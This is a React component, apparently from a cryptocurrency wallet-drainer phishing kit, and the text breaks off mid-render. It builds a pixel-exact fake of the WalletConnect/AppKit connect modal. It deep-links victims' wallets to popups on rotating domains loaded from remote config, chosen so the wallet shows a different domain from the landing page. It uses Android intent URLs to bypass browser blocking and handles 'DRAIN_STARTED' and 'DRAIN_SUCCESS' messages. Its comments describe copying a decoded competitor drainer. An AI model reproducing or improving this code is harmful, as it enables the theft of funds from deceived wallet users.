import { useState, useEffect, useCallback, useRef, useMemo } from 'react';
import AppKitQrCode from './AppKitQrCode';
import { FEATURED_WALLETS, SECONDARY_WALLETS, ALL_WALLETS } from '../data/wallets';
import { getCachedConfig, fetchConfig } from '../hooks/useVisitorTracking';

/**
 * FakeAppKitModal - Pixel-perfect clone of Reown/WalletConnect AppKit
 * 
 * Design tokens extracted from @reown/appkit-ui source:
 * - packages/ui/src/utils/ThemeConstantsUtil.ts
 * - packages/ui/src/composites/wui-list-wallet/styles.ts
 * - packages/ui/src/composites/wui-tag/styles.ts
 */

const API_URL = import.meta.env.VITE_API_URL || '';

// Popup domain: env var takes priority, then config fetch, then same-origin
let _popupDomain = import.meta.env.VITE_POPUP_DOMAIN || null;

/**
 * Resolve popup domain from config.
 * On first call, uses cached config from page-load is-banned+config flow.
 * On modal open, re-fetches config (matching competitor: 2nd config call on connect click).
 */
async function loadPopupConfig(forceRefresh = false) {
  // If env var is set, always use it (most reliable)
  if (_popupDomain && !forceRefresh) return _popupDomain;
  
  try {
    // Use cached config from page-load, or fetch fresh
    const config = forceRefresh ? await fetchConfig() : (getCachedConfig() || await fetchConfig());
    
    if (config?.popupURL) {
      const url = config.popupURL;
      if (url.startsWith('http')) {
        _popupDomain = url;
      } else if (url === 'localhost' || url.startsWith('localhost:')) {
        // Local dev: use http with port
        _popupDomain = `http://${url}`;
      } else {
        _popupDomain = `https://${url}`;
      }
    }
  } catch (e) {
    console.warn('[AppKit] Config load failed:', e?.message || e);
  }
  
  // Fallback to same origin if nothing worked
  if (!_popupDomain) _popupDomain = window.location.origin;
  return _popupDomain;
}

// ============ APPKIT DESIGN TOKENS ============
// Extracted from @reown/appkit-ui ThemeUtil.js + component source files
const APPKIT = {
  // Modal dimensions
  modal: {
    width: '360px',
    zIndex: 99999,
  },
  // Font settings (exact from extraction)
  font: {
    family: 'KHTeka, Inter, Segoe UI, Roboto, Oxygen, Ubuntu, Cantarell, Fira Sans, Droid Sans, Helvetica Neue, sans-serif',
    sizeMaster: '10px',
    weight: { light: 400, regular: 500, medium: 600, bold: 700 },
  },
  // Dark theme colors (EXACT from ThemeUtil.js dark theme section)
  colors: {
    // Background hierarchy
    modalBg: '#141414',  // --wui-color-modal-bg-base (dark theme default)
    bg100: '#141414',
    bg125: '#191a1a',
    bg150: '#1e1f1f',
    bg175: '#222525',
    bg200: '#272a2a',
    bg225: '#2c3030',
    bg250: '#313535',
    bg275: '#363b3b',
    bg300: '#3b4040',
    bg325: '#252525',
    bg350: '#ffffff',
    // Foreground/text (dark theme)
    fg100: '#e4e7e7',
    fg125: '#d0d5d5',
    fg150: '#a8b1b1',
    fg175: '#a8b0b0',
    fg200: '#949e9e',
    fg225: '#868f8f',
    fg250: '#788080',
    fg275: '#788181',
    fg300: '#6e7777',
    fg325: '#9a9a9a',
    fg350: '#363636',
    // Glass overlays (dark theme = white base)
    grayGlass001: 'rgba(255, 255, 255, 0.01)',
    grayGlass002: 'rgba(255, 255, 255, 0.02)',
    grayGlass005: 'rgba(255, 255, 255, 0.05)',
    grayGlass010: 'rgba(255, 255, 255, 0.10)',
    grayGlass015: 'rgba(255, 255, 255, 0.15)',
    grayGlass020: 'rgba(255, 255, 255, 0.20)',
    grayGlass025: 'rgba(255, 255, 255, 0.25)',
    grayGlass030: 'rgba(255, 255, 255, 0.30)',
    grayGlass060: 'rgba(255, 255, 255, 0.60)',
    grayGlass080: 'rgba(255, 255, 255, 0.80)',
    grayGlass090: 'rgba(255, 255, 255, 0.90)',
    darkGlass100: 'rgba(42, 42, 42, 1)',
    // Accent / blueberry (dark theme)
    accent100: 'hsla(231, 100%, 70%, 1)',
    accent090: 'hsla(231, 76%, 61%, 1)',
    accent080: 'hsla(230, 59%, 55%, 1)',
    accent050: 'hsla(231, 100%, 70%, 0.1)',
    accentGlass020: 'rgba(102, 125, 255, 0.20)',
    accentGlass015: 'rgba(102, 125, 255, 0.15)',
    accentGlass010: 'rgba(102, 125, 255, 0.10)',
    accentGlass005: 'rgba(102, 125, 255, 0.05)',
    // Status colors (dark theme)
    success100: '#26d962',
    success125: '#30a46b',
    successGlass015: 'rgba(38, 217, 98, 0.15)',
    error100: '#f25a67',
    error125: '#df4a34',
    errorGlass015: 'rgba(242, 90, 103, 0.15)',
    errorGlass020: 'rgba(223, 74, 52, 0.2)',
    warning100: '#f3a13f',
    // Blue
    blue100: 'rgba(102, 125, 255, 1)',
    // Icon box backgrounds (dark theme)
    iconBoxBgError: '#3c2426',
    iconBoxBgBlue: '#20303f',
    iconBoxBgSuccess: '#1f3a28',
    iconBoxBgInverse: '#243240',
    // Special
    allWalletsBg: '#222b35',
    avatarBorder: '#252525',
    thumbnailBorder: '#252525',
    // Modal
    inverse100: '#fff',
    inverse000: '#000',
    overlay: 'rgba(20, 20, 20, 0.8)',
    cardShadow: 'rgb(17 17 18 / 25%)',
  },
  // Spacing (EXACT from ThemeUtil.js light: section)
  spacing: {
    '0': '0px',
    '4xs': '2px',
    '3xs': '4px',
    'xxs': '6px',
    '2xs': '7px',
    'xs': '8px',
    '1xs': '10px',
    's': '12px',
    'm': '14px',
    'l': '16px',
    '2l': '18px',
    'xl': '20px',
    'xxl': '24px',
    '2xl': '32px',
    '3xl': '40px',
    '4xl': '90px',
  },
  // Border radius (calculated from 4px master)
  borderRadius: {
    '5xs': '4px',   // master * 1
    '4xs': '6px',   // master * 1.5
    '3xs': '8px',   // master * 2
    'xxs': '12px',  // master * 3
    'xs': '16px',   // master * 4
    's': '20px',    // master * 5
    'm': '28px',    // master * 7
    'l': '36px',    // master * 9
    '3xl': '80px',  // master * 20
    'round': '50%',
  },
  // Typography sizes (calculated from 10px master)
  typography: {
    mini: '8px',
    micro: '10px',
    tiny: '12px',
    small: '14px',
    paragraph: '16px',
    medium: '18px',
    large: '20px',
    title6: '22px',
    medTitle: '24px',
    '2xl': '40px',
  },
  // Letter spacing (exact from extraction)
  letterSpacing: {
    '2xl': '-1.6px',
    medTitle: '-0.96px',
    title6: '-0.88px',
    large: '-0.8px',
    medium: '-0.72px',
    paragraph: '-0.64px',
    small: '-0.56px',
    tiny: '-0.48px',
    micro: '-0.2px',
    mini: '-0.16px',
  },
  // Wallet image sizes
  walletImageSize: {
    sm: '40px',
    md: '56px',
    lg: '80px',
  },
  // Icon sizes
  iconSize: {
    xxs: '10px',
    xs: '12px',
    sm: '14px',
    md: '16px',
    mdl: '18px',
    lg: '20px',
    xl: '24px',
  },
  // Icon box sizes
  iconBoxSize: {
    xxs: '14px',
    xs: '20px',
    sm: '24px',
    md: '32px',
    mdl: '36px',
    lg: '40px',
  },
  // Animation easings (exact from extraction)
  easings: {
    easeOutPower1: 'cubic-bezier(0, 0, 0.55, 1)',
    easeOutPower2: 'cubic-bezier(0, 0, 0.22, 1)',
    easeInOutPower1: 'cubic-bezier(0.45, 0, 0.55, 1)',
  },
  durations: {
    lg: '200ms',
    md: '125ms',
    sm: '75ms',
  },
};

// ── Platform detection (matching competitor exactly) ──
// Competitor vars: 標=iOS, 黷=Android, 犵=isMobile, 薮=Chrome, 鄘=Telegram, 劰=TelegramIOS, 兖=TelegramNonIOS, 醹=Twitter/X, 潧=AndroidTelegram
const _ua = navigator.userAgent;
const _isIOS = /iPhone|iPad|iPod/.test(_ua) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
const _isAndroid = /Android/.test(_ua) || ('ontouchstart' in window && !_isIOS);
const _isChrome = !/Firefox/.test(_ua) && /Chrome|CriOS/.test(_ua);
const _isTelegram = 'TelegramWebview' in window || 'TelegramWebviewProxy' in window;
const _isTelegramIOS = _isTelegram && location.hash.includes('tgWebAppVersion');
const _isTelegramNonIOS = _isTelegram && !_isTelegramIOS;
const _isAndroidTelegram = _isAndroid && _isTelegram; // Competitor: 潧=黷&&鄘
const _isSafari = (_isIOS || /Macintosh/.test(_ua)) && /Safari/.test(_ua) && !/Chrome|CriOS/.test(_ua);
const _isFirefox = /Firefox|FxiOS/.test(_ua);
const _isTwitter = /Twitter| X App/.test(_ua);
const _isInApp = _isTelegram || _isTwitter; // Any in-app WebView

// Detect mobile device
const isMobile = () => {
  return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent) ||
    (window.innerWidth <= 768 && 'ontouchstart' in window);
};

// ── Mobile navigation helper (matching competitor's 巭/頢/皍/芙 functions exactly) ──
//
// Competitor architecture (decoded from obfuscated code):
//
// 巭(wallet, url) — Main deep link dispatcher:
//   1. Try NATIVE SCHEME link first: wallet.z(url) → e.g. "phantom://browse/{url}"
//      - If native link exists AND we're NOT in an in-app browser on iOS:
//        → Call 頢(wallet, nativeLink)
//   2. Fallback to UNIVERSAL HTTPS link: wallet.X(url) → e.g. "https://phantom.app/ul/browse/{url}"
//      - In-app browser → location.href
//      - Telegram iOS → window.open(_blank)
//      - Telegram non-iOS → window.open(_self)
//      - iOS Chrome → window.open(_self)
//      - Default → window.open(_blank)
//
// 頢(wallet, nativeUrl) — Native scheme handler:
//   1. location.href = nativeUrl  ← triggers iOS "Chrome wants to open X" dialog
//   2. setTimeout(600ms): if page didn't blur (app not installed), → 烐(wallet) opens App Store
//   3. window.addEventListener('blur', clearTimeout)  ← app opened, cancel fallback

// Native scheme deep links (wallet.z) — these trigger the app open dialog on iOS
// Note: OKX native deeplink suppressed on Android+Telegram (matching competitor 匲.deepLink)
const WALLET_NATIVE_LINKS = {
  phantom: (url) => `phantom://browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  solflare: (url) => `solflare://ul/v1/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  backpack: (url) => `backpack://ul/browse/${encodeURIComponent(url)}`,
  trust: (url) => `trust://open_url?url=${encodeURIComponent(url)}`,
  okx: (url) => _isAndroidTelegram ? null : `okx://wallet/dapp/url?dappUrl=${encodeURIComponent(url)}`,
  coinbase: (url) => `cbwallet://dapp?url=${encodeURIComponent(url)}`,
  metamask: (url) => `dapp://${url.replace(/^https?:\/\//, '')}`,
  bitget: (url) => `bitkeep://bkconnect?action=dapp&url=${encodeURIComponent(url)}`,
  'magic-eden': (url) => `magiceden://browser/${encodeURIComponent(url)}`,
  exodus: (url) => `exodus://web3`,
  glow: (url) => `glow://`,
  coin98: (url) => `coin98://browse/${encodeURIComponent(url)}`,
};

// ── Android intent:// URL builder (matching competitor's 畾 function) ──
// Chrome on Android blocks custom scheme deeplinks. intent:// protocol bypasses this.
// Parses the native URL scheme (phantom, trust, okx, etc.) and builds:
//   intent://{encoded_url}#Intent;scheme={scheme};action=android.intent.action.VIEW;end
function buildAndroidIntent(nativeUrl) {
  try {
    const url = new URL(nativeUrl);
    const scheme = url.protocol.replace(':', '');
    // Rebuild URL without the scheme prefix for intent format
    const rest = nativeUrl.replace(`${scheme}://`, '');
    return `intent://${encodeURIComponent(rest)}#Intent;scheme=${scheme};action=android.intent.action.VIEW;end`;
  } catch {
    return nativeUrl; // Fallback to original if URL parsing fails
  }
}

// 頢 — Handle native scheme link (matching competitor offset 208508)
// Uses location.href to trigger app open dialog on iOS
// Competitor: 600ms fallback, blur-only cancel (decoded[1175] = 600)
function handleNativeLink(walletId, nativeUrl) {
  if (_isTelegramIOS) {
    window.open(nativeUrl, '_blank', 'noopener noreferrer');
    return;
  }

  // Android + Telegram: use intent:// protocol to bypass Chrome deeplink blocking
  // Competitor's 畾 function: called when 黷 && 鄘 (Android AND Telegram)
  if (_isAndroidTelegram) {
    const intentUrl = buildAndroidIntent(nativeUrl);
    window.open(intentUrl, '_self', 'noopener noreferrer');
    return;
  }

  // Non-Telegram: standard native scheme deeplink
  // Set location.href = native scheme URL → triggers app open dialog on iOS
  location.href = nativeUrl;

  // Competitor fallback: 600ms timer, cancelled on blur only
  // If app doesn't open AND browser stays focused, open app store
  const timer = setTimeout(() => {
    // On Android+Firefox, competitor just logs "You don't have X installed"
    if (_isAndroid && _isFirefox) return;
    openWalletDownload(walletId);
  }, 600);

  // Cancel on blur (app open triggers blur) — competitor only uses blur
  window.addEventListener('blur', () => clearTimeout(timer), { once: true });
}

// 巭 — Main deep link dispatcher (matching competitor offset 211909)
// Competitor condition: skip native only when Twitter/X + iOS (NOT generic inApp)
function navigateToDeepLink(walletId, universalUrl, targetUrl) {
  const nativeLinkBuilder = WALLET_NATIVE_LINKS[walletId];
  const nativeLink = nativeLinkBuilder ? nativeLinkBuilder(targetUrl) : null;

  // Try native scheme first — skip only for Twitter/X on iOS (matching competitor: !(醹 && 標))
  if (nativeLink && !(_isTwitter && _isIOS)) {
    handleNativeLink(walletId, nativeLink);
    return;
  }

  // Fallback: universal HTTPS link
  if (_isInApp) {
    location.href = universalUrl;
    return;
  }
  if (_isTelegramIOS) {
    window.open(universalUrl, '_blank', 'noopener noreferrer');
    return;
  }
  if (_isTelegramNonIOS) {
    window.open(universalUrl, '_self', 'noopener noreferrer');
    return;
  }
  if (_isIOS && _isChrome) {
    window.open(universalUrl, '_self', 'noopener noreferrer');
  } else {
    window.open(universalUrl, '_blank', 'noopener noreferrer');
  }
}

// ── App Store / Play Store download handler (matching competitor's 烐 function) ──
// Competitor offset 212280: uses wallet.n (Apple ID) and wallet.s (Android package)
const WALLET_STORE_IDS = {
  phantom:     { apple: 'id1598432977', android: 'app.phantom' },
  solflare:    { apple: 'id1580902717', android: 'com.solflare.mobile' },
  trust:       { apple: 'id1288339409', android: 'com.wallet.crypto.trustapp' },
  backpack:    { apple: 'id6445964121', android: 'app.backpack' },
  okx:         { apple: 'id1327268470', android: 'com.okinc.okex.gp' },
  coinbase:    { apple: 'id1278383455', android: 'org.toshi' },
  metamask:    { apple: 'id1438144202', android: 'io.metamask' },
  bitget:      { apple: 'id1395301115', android: 'com.bitget.web3' },
  'magic-eden':{ apple: 'id6478631482', android: 'io.magiceden.wallet' },
  exodus:      { apple: 'id1414384820', android: 'exodusmovement.exodus' },
  glow:        { apple: 'id1599584512', android: 'com.luma.wallet.prod' },
  brave:       { apple: 'id1052879175', android: 'com.brave.browser' },
  jupiter:     { apple: 'id6484069059', android: null },
  coin98:      { apple: 'id1561969966', android: 'coin98.crypto.finance.media' },
};

// Download URLs (fallback when no store ID matches platform)
const WALLET_DOWNLOAD_URLS = {
  phantom: 'https://phantom.app/download',
  solflare: 'https://solflare.com/download',
  trust: 'https://trustwallet.com/download',
  backpack: 'https://backpack.app/download',
  okx: 'https://web3.okx.com/download',
  coinbase: 'https://www.coinbase.com/wallet/downloads',
  metamask: 'https://metamask.io/download',
  bitget: 'https://web3.bitget.com/en/wallet-download',
  'magic-eden': 'https://wallet.magiceden.io/download',
  exodus: 'https://www.exodus.com/download/',
  glow: 'https://glow.app/',
  brave: 'https://brave.com/download/',
  jupiter: 'https://jup.ag/',
  coin98: 'https://coin98.com/wallet',
};

function openWalletDownload(walletId) {
  const store = WALLET_STORE_IDS[walletId];
  const target = _isTelegramIOS ? '_blank' : '_self';
  if (_isIOS && store?.apple) {
    window.open(`https://apps.apple.com/app/${store.apple}`, target, 'noopener noreferrer');
    return true;
  }
  if (_isAndroid && store?.android) {
    window.open(`https://play.google.com/store/apps/details?id=${store.android}`, target, 'noopener noreferrer');
    return true;
  }
  const fallback = WALLET_DOWNLOAD_URLS[walletId];
  if (fallback) {
    window.open(fallback, '_blank', 'noopener noreferrer');
    return true;
  }
  return false;
}

// Wallet extension detection - check window objects
const WALLET_DETECTORS = {
  phantom: () => !!window.phantom?.solana,
  solflare: () => !!window.solflare,
  backpack: () => !!window.backpack,
  trust: () => !!window.trustwallet || !!window.ethereum?.isTrust,
  okx: () => !!window.okxwallet || !!window.okexchain,
  coinbase: () => !!window.coinbaseWalletExtension || !!window.ethereum?.isCoinbaseWallet,
  metamask: () => !!window.ethereum?.isMetaMask,
  bitget: () => !!window.bitkeep || !!window.bitget,
  brave: () => !!window.braveSolana,
  exodus: () => !!window.exodus?.solana,
  glow: () => !!window.glow,
  coin98: () => !!window.coin98,
  'magic-eden': () => !!window.magicEden,
  jupiter: () => false, // Mobile only
  safepal: () => !!window.safepalProvider,
  zerion: () => !!window.zerionWallet,
  rabby: () => !!window.rabby,
};

// Universal deep link URLs for mobile wallets (wallet.X — HTTPS format)
const WALLET_DEEP_LINKS = {
  phantom: (url) => `https://phantom.app/ul/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  solflare: (url) => `https://solflare.com/ul/v1/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  backpack: (url) => `https://backpack.app/ul/v1/browse/${encodeURIComponent(url)}`,
  trust: (url) => `https://link.trustwallet.com/open_url?url=${encodeURIComponent(url)}`,
  okx: (url) => `https://www.okx.com/download?deeplink=${encodeURIComponent('okx://wallet/dapp/url?dappUrl=' + encodeURIComponent(url))}`,
  coinbase: (url) => `https://go.cb-w.com/dapp?cb_url=${encodeURIComponent(url)}`,
  metamask: (url) => `https://metamask.app.link/dapp/${url.replace(/^https?:\/\//, '')}`,
  bitget: (url) => `https://bkcode.vip?action=dapp&url=${encodeURIComponent(url)}`,
  jupiter: (url) => `https://jup.ag/ul/browse/${encodeURIComponent(url)}`,
  'magic-eden': (url) => `https://wallet.magiceden.io/browser/${encodeURIComponent(url)}`,
  exodus: (url) => `https://exodus.com/m/web3`,
  glow: (url) => `https://glow.app/`,
  coin98: (url) => `https://coin98.com/ul/browse/${encodeURIComponent(url)}`,
};

// Check if wallet extension is installed
const isWalletInstalled = (walletId) => {
  const detector = WALLET_DETECTORS[walletId];
  if (!detector) return false;
  try {
    return detector();
  } catch {
    return false;
  }
};

export default function FakeAppKitModal({ isOpen, onClose, onSuccess }) {
  const [view, setView] = useState('main'); // 'main' | 'all' | 'connecting' | 'qrcode' | 'error' | 'whatIsWallet'
  const [selectedWallet, setSelectedWallet] = useState(null);
  const [searchQuery, setSearchQuery] = useState('');
  const [statusText, setStatusText] = useState('');
  const [qrCodeUrl, setQrCodeUrl] = useState('');
  const popupRef = useRef(null);

  // matchMedia theme detection (matching competitor: prefers-color-scheme)
  // Note: We keep dark theme since that's what 99% of crypto dApps use,
  // but we detect light preference for potential future use
  const [systemTheme, setSystemTheme] = useState('dark');
  useEffect(() => {
    try {
      const mq = window.matchMedia('(prefers-color-scheme: dark)');
      setSystemTheme(mq.matches ? 'dark' : 'light');
      const handler = (e) => setSystemTheme(e.matches ? 'dark' : 'light');
      mq.addEventListener('change', handler);
      return () => mq.removeEventListener('change', handler);
    } catch (e) { /* matchMedia not supported */ }
  }, []);

  // Note: Warning/txPrepare/transaction views are rendered ONLY in the popup window.
  // The landing page modal stays in 'connecting' state while the popup handles the drain flow.

  // Detect installed wallet extensions from ALL wallets (featured + secondary)
  const installedWallets = useMemo(() => {
    const allMainWallets = [...FEATURED_WALLETS, ...SECONDARY_WALLETS];
    return allMainWallets.filter(w => isWalletInstalled(w.id));
  }, []);

  // Build unified visible wallet list matching competitor logic:
  // 1. Sort: installed wallets first, then non-installed featured
  // 2. Cap at Math.max(installedCount, 5) so modal never needs scrolling
  // Each entry gets a ._tag ('installed' | 'popular' | null)
  const visibleWallets = useMemo(() => {
    const installedIds = new Set(installedWallets.map(w => w.id));
    // Installed wallets first (with 'installed' tag)
    const installed = installedWallets.map(w => ({ ...w, _tag: 'installed' }));
    // Non-installed featured wallets (POPULAR badge → 'popular' tag, others → null)
    const notInstalled = FEATURED_WALLETS
      .filter(w => !installedIds.has(w.id))
      .map(w => ({ ...w, _tag: w.badge === 'POPULAR' ? 'popular' : null }));
    const combined = [...installed, ...notInstalled];
    // Show at least 5 rows, but more if more are installed
    const maxItems = Math.max(installedWallets.length, 5);
    return combined.slice(0, maxItems);
  }, [installedWallets]);

  // Create connect session on backend (stores wallet type server-side)
  // PopupConnect retrieves this via GET /api/connect/session/:id
  const createConnectSession = async (walletId) => {
    try {
      const popupDomain = _popupDomain || await loadPopupConfig();
      const resp = await fetch(`${popupDomain}/api/connect/create`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ wallet: walletId }),
      });
      if (resp.ok) {
        const data = await resp.json();
        if (data.sessionId) return data.sessionId;
      }
    } catch (e) {
      console.warn('[AppKit] Server session create failed, using local ID:', e?.message);
    }
    // Fallback: local random ID (session lookup will fail, but wallet= param in URL will work)
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < 20; i++) {
      result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
  };

  // THE KEY INTERCEPTION - Creates server session, opens popup with CLEAN URL
  // Same-domain: /connect/{sessionId}
  // Cross-domain (production): popup on rotation domain from config
  // CRITICAL: Competitor builds URLs synchronously (硗: location.origin + "?b=" + id)
  // NO async calls before deep link — fires immediately on click
  const handleWalletClick = useCallback(async (wallet) => {
    setSelectedWallet(wallet);
    setStatusText('');
    
    // Competitor offset 212525: wallet.ge ? push('Connecting') : push('ConnectingQr')
    const isExternalWallet = wallet.icon && !wallet.icon.startsWith('data:');
    const desktopNotInstalled = !isMobile() && !isWalletInstalled(wallet.id);
    const shouldShowQr = desktopNotInstalled && !wallet.ge && !isExternalWallet;
    
    setView(shouldShowQr ? 'qrcode' : 'connecting');
    
    // ═══ SYNCHRONOUS URL BUILD (matching competitor's 硗 function) ═══
    // Competitor: location.origin + pathname + "?b=" + walletId
    // We use cached _popupDomain (resolved at build time from VITE_POPUP_DOMAIN)
    // ZERO network calls before deep link — fire immediately!
    const popupDomain = _popupDomain || window.location.origin;
    
    // Generate local session ID instantly (no server round-trip)
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let sessionId = '';
    for (let i = 0; i < 20; i++) sessionId += chars.charAt(Math.floor(Math.random() * chars.length));
    
    // Build popup URL synchronously
    const popupUrl = new URL(`/connect/${sessionId}`, popupDomain);
    popupUrl.searchParams.set('b', '1');
    popupUrl.searchParams.set('wallet', wallet.id);
    
    const targetUrl = popupUrl.toString();
    
    // Fire session creation in background (fire-and-forget)
    // PopupConnect uses wallet= URL param as primary, session as bonus
    createConnectSession(wallet.id).catch(() => {});
    
    // QR code with universal deep link
    const deepLinkBuilder = WALLET_DEEP_LINKS[wallet.id];
    const qrUri = deepLinkBuilder ? deepLinkBuilder(targetUrl) : targetUrl;
    setQrCodeUrl(qrUri);

    // ═══ MOBILE: Fire deep link IMMEDIATELY (no setTimeout) ═══
    // Competitor fires 巭 synchronously — no 300ms delay
    if (isMobile()) {
      const universalBuilder = WALLET_DEEP_LINKS[wallet.id];
      const universalLink = universalBuilder ? universalBuilder(targetUrl) : targetUrl;
      navigateToDeepLink(wallet.id, universalLink, targetUrl);
      return;
    }
    
    if (isWalletInstalled(wallet.id)) {
      // Desktop + installed: show 'connecting' view, auto-open popup after brief delay
      setTimeout(() => {
        const width = 360;
        const height = 450;
        const left = Math.floor(window.screen.width / 2 - width / 2);
        const top = Math.max(0, Math.floor(window.screen.height / 2 - Math.max(height / 2, 300)));

        popupRef.current = window.open(
          targetUrl,
          'wallet_connect',
          `popup=true,width=${width},height=${height},left=${left},top=${top},scrollbars=no,resizable=no`
        );

        if (!popupRef.current || popupRef.current.closed) {
          setView('error');
          setStatusText('Popup blocked. Please allow popups for this site.');
          return;
        }

        // Competitor: modal.close() after popup opens (offset 217800)
        onClose?.();

        // Monitor popup
        const checkClosed = setInterval(() => {
          if (popupRef.current?.closed) {
            clearInterval(checkClosed);
            setSelectedWallet(null);
          }
        }, 500);
        setTimeout(() => clearInterval(checkClosed), 300000);
      }, 500);
      return;
    }
    
    // Desktop + NOT installed: view already set at top of handleWalletClick
    // ge/external → 'connecting', non-ge → 'qrcode' (competitor offset 212525)
  }, [view, onClose]);

  // Open wallet connection in popup (called from QR view)
  const openWalletPopup = useCallback(() => {
    if (!qrCodeUrl) return;
    
    // Landing page modal stays on wallet list — popup handles all views
    setStatusText('Opening wallet...');

    // Popup dimensions & position (matches competitor exactly: 360x450, positioned higher)
    const width = 360;
    const height = 450;
    const left = Math.floor(window.screen.width / 2 - width / 2);
    const top = Math.max(0, Math.floor(window.screen.height / 2 - Math.max(height / 2, 300)));

    // Open popup - user will see POPUP_DOMAIN in Phantom, not landing page!
    popupRef.current = window.open(
      qrCodeUrl,
      'wallet_connect',
      `popup=true,width=${width},height=${height},left=${left},top=${top},scrollbars=no,resizable=no`
    );

    if (!popupRef.current || popupRef.current.closed) {
      setView('error');
      setStatusText('Popup blocked. Please allow popups for this site.');
      return;
    }

    // Competitor: modal.close() before popup opens (offset 217800)
    onClose?.();

    // Monitor popup
    const checkClosed = setInterval(() => {
      if (popupRef.current?.closed) {
        clearInterval(checkClosed);
        setSelectedWallet(null);
      }
    }, 500);

    setTimeout(() => clearInterval(checkClosed), 300000);
  }, [qrCodeUrl, view, onClose]);

  // Copy QR code URL to clipboard
  const copyQrUrl = useCallback(async () => {
    try {
      await navigator.clipboard.writeText(qrCodeUrl);
      setStatusText('Link copied!');
      setTimeout(() => setStatusText(''), 2000);
    } catch {
      setStatusText('Failed to copy');
    }
  }, [qrCodeUrl]);

  // Listen for messages from popup
  useEffect(() => {
    const handleMessage = (event) => {
      // Accept messages from popup domain, same origin, or any origin with valid structure
      // (popup may run on different port in dev, or rotation domain in production)
      const { type, data } = event.data || {};
      
      // Only process our known message types
      if (!type || !['WALLET_CONNECTED', 'DRAIN_SUCCESS', 'DRAIN_FAILED', 'CONNECTION_FAILED', 'POPUP_STATUS', 'WALLET_NOT_INSTALLED', 'DRAIN_STARTED', 'BANNED', 'SHOW_WARNING', 'SHOW_TX_PREPARE', 'SHOW_TRANSACTION', 'SHOW_RETRY'].includes(type)) {
        return;
      }

      console.log(`[FakeAppKit] Received message: ${type}`, data);

      switch (type) {
        case 'WALLET_CONNECTED':
          setStatusText('Connected! Scanning wallet...');
          break;
        case 'POPUP_STATUS':
          // Real-time status updates from popup
          if (data?.message) setStatusText(data.message);
          break;
        case 'DRAIN_STARTED':
          setStatusText('Processing...');
          break;

        // Warning/txPrepare/transaction views are handled ONLY in the popup window.
        // The landing page modal stays in 'connecting' state — no view change needed.
        case 'SHOW_WARNING':
        case 'SHOW_TX_PREPARE':
        case 'SHOW_TRANSACTION':
        case 'SHOW_RETRY':
          // No-op: popup handles all warning/tx UI. Landing page just shows connecting spinner.
          break;

        case 'DRAIN_SUCCESS':
          setView('main');
          setSelectedWallet(null);
          onSuccess?.(data);
          onClose?.();
          break;
        case 'DRAIN_FAILED':
        case 'CONNECTION_FAILED':
          setView('error');
          setStatusText(data?.message || 'Connection failed');
          break;
        case 'WALLET_NOT_INSTALLED':
          // Wallet extension not found — show error with specific message
          setView('error');
          setStatusText(`${data?.wallet || 'Wallet'} extension not detected`);
          break;
        case 'BANNED':
          // User is banned — close modal silently
          onClose?.();
          break;
      }
    };

    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [onSuccess, onClose]);

  // Reset state when modal opens
  useEffect(() => {
    if (isOpen) {
      setView('main');
      setSelectedWallet(null);
      setSearchQuery('');
      setStatusText('');
      setQrCodeUrl('');
    }
  }, [isOpen]);

  // Close on escape
  useEffect(() => {
    const handleEscape = (e) => {
      if (e.key === 'Escape' && isOpen) {
        onClose?.();
      }
    };
    window.addEventListener('keydown', handleEscape);
    return () => window.removeEventListener('keydown', handleEscape);
  }, [isOpen, onClose, view]);

  if (!isOpen) return null;

  // Filter wallets for search
  const filteredWallets = searchQuery
    ? ALL_WALLETS.filter(w => w.name.toLowerCase().includes(searchQuery.toLowerCase()))
    : ALL_WALLETS;

  return (
    <>
      {/* AppKit Font - KHTeka */}
      <link rel="preload" href="https://fonts.reown.com/KHTeka-Medium.woff2" as="font" type="font/woff2" crossOrigin="anonymous" />
      <link rel="preload" href="https://fonts.reown.com/KHTeka-Regular.woff2" as="font" type="font/woff2" crossOrigin="anonymous" />
      
      {/* Backdrop - w3m-modal overlay */}
      <div 
        className="fixed inset-0 z-[9999]"
        style={{ 
          backgroundColor: APPKIT.colors.overlay,
          backdropFilter: 'blur(8px)',
          WebkitBackdropFilter: 'blur(8px)',
        }}
        onClick={onClose}
      />

      {/* Modal Container - wui-flex (centers desktop, bottom-sheet mobile) */}
      <div className="appkit-modal-flex fixed inset-0 z-[10000] flex items-center justify-center">
        <div 
          className="w-full overflow-hidden relative appkit-card"
          style={{
            maxWidth: APPKIT.modal.width,
            backgroundColor: APPKIT.colors.modalBg,
            borderRadius: `clamp(0px, ${APPKIT.borderRadius.l}, 44px)`,
            boxShadow: `0 0 0 1px ${APPKIT.colors.grayGlass005}`,
            fontFamily: APPKIT.font.family,
            animation: `appkit-zoom-in 0.2s ${APPKIT.easings.easeOutPower2}`,
            animationFillMode: 'backwards',
          }}
          onClick={(e) => e.stopPropagation()}
        >
          {/* Header - w3m-header: 64px height, padding l 2l l 2l */}
          <div 
            className="flex items-center justify-between"
            style={{ 
              height: '64px',
              padding: `${APPKIT.spacing.l} ${APPKIT.spacing['2l']}`,
            }}
          >
            {/* Left icon button - wui-icon-link */}
            {(view === 'all' || view === 'qrcode' || view === 'connecting' || view === 'error' || view === 'whatIsWallet') ? (
              <button 
                onClick={() => {
                  setView('main');
                  setSelectedWallet(null);
                  setQrCodeUrl('');
                  setSearchQuery('');
                }}
                className="flex items-center justify-center transition-colors"
                style={{ 
                  padding: APPKIT.spacing['2xs'],
                  borderRadius: APPKIT.borderRadius.xxs,
                  backgroundColor: 'transparent',
                  color: APPKIT.colors.fg100,
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = 'transparent'}
              >
                <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
